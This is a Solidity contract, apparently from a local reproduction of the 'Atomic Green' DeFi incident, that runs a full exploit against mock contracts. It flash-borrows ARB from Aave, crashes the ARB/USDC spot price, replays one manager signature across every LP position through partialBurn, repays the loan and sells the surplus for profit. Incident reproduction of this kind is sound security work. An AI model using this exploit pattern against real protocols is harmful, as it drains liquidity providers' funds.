// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { MockERC20 } from "./mocks/MockERC20.sol";
import { MockUniswapV3Pool } from "./mocks/MockUniswapV3Pool.sol";
import { MockAavePool, IFlashLoanReceiver } from "./mocks/MockAavePool.sol";
import { MockExitRouter } from "./mocks/MockExitRouter.sol";
import { IAtomicGreenManager } from "./interfaces/IAtomicGreenManager.sol";

/// @notice Local attack contract for the Atomic Green reproduction.
///         1. Flash-borrows ARB from Aave.
///         2. Dumps it into the ARB/USDC pool, crashing the spot.
///         3. Replays one manager signature across every LP position.
///         4. Repays the flash loan from the burned ARB.
///         5. Sells the surplus ARB through the exit route.
contract AtomicGreenAttack is IFlashLoanReceiver {
    address public immutable owner;
    IAtomicGreenManager public immutable manager;
    MockUniswapV3Pool public immutable pool;
    MockAavePool public immutable aave;
    MockERC20 public immutable arb;
    MockERC20 public immutable usdc;
    MockExitRouter public immutable exitRouter;
    address public immutable feeSink;

    uint256[] public positionIds;
    uint256 public burnAmount;
    bytes public signature;

    constructor(
        IAtomicGreenManager _manager,
        MockUniswapV3Pool _pool,
        MockAavePool _aave,
        MockERC20 _arb,
        MockERC20 _usdc,
        MockExitRouter _exitRouter,
        address _feeSink,
        uint256[] memory _positionIds,
        uint256 _burnAmount,
        bytes memory _signature
    ) {
        require(_feeSink != address(0), "zero fee sink");
        owner = msg.sender;
        manager = _manager;
        pool = _pool;
        aave = _aave;
        arb = _arb;
        usdc = _usdc;
        exitRouter = _exitRouter;
        feeSink = _feeSink;
        positionIds = _positionIds;
        burnAmount = _burnAmount;
        signature = _signature;
    }

    function run(uint256 flashAmount, uint256 minProfit) external {
        require(msg.sender == owner, "not owner");
        aave.flashLoan(address(this), address(arb), flashAmount, abi.encode(minProfit));
    }

    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata params)
        external
        override
        returns (bool)
    {
        require(msg.sender == address(aave), "only aave");
        require(asset == address(arb), "wrong asset");
        uint256 minProfit = abi.decode(params, (uint256));

        // 1. Crash the ARB/USDC spot with the flash-loaned ARB.
        require(arb.approve(address(pool), amount), "approve failed");
        uint256 usdcOut = pool.swapArbForUsdc(amount, 0, address(this));

        // The USDC.e leg was reallocated through the protocol/vault accounting
        // in the real incident. Send it to the fee sink so it is not counted as
        // attacker profit in this net-effect model.
        require(usdc.transfer(feeSink, usdcOut), "transfer failed");

        // 2. Replay the single manager signature across every position.
        for (uint256 i = 0; i < positionIds.length; i++) {
            // Replaying the same authorization in a loop is the attack itself.
            // forge-lint: disable-next-line(calls-loop)
            manager.partialBurn(positionIds[i], burnAmount, address(this), signature);
        }

        // 3. Repay the flash loan.
        uint256 owed = amount + premium;
        require(arb.balanceOf(address(this)) >= owed, "cannot repay");
        require(arb.transfer(address(aave), owed), "transfer failed");

        // 4. Sell the surplus ARB through the exit route.
        uint256 surplus = arb.balanceOf(address(this));
        require(arb.approve(address(exitRouter), surplus), "approve failed");
        uint256 profit = exitRouter.swapArbForUsdc(surplus, minProfit, owner);
        require(profit >= minProfit, "min profit");

        return true;
    }
}
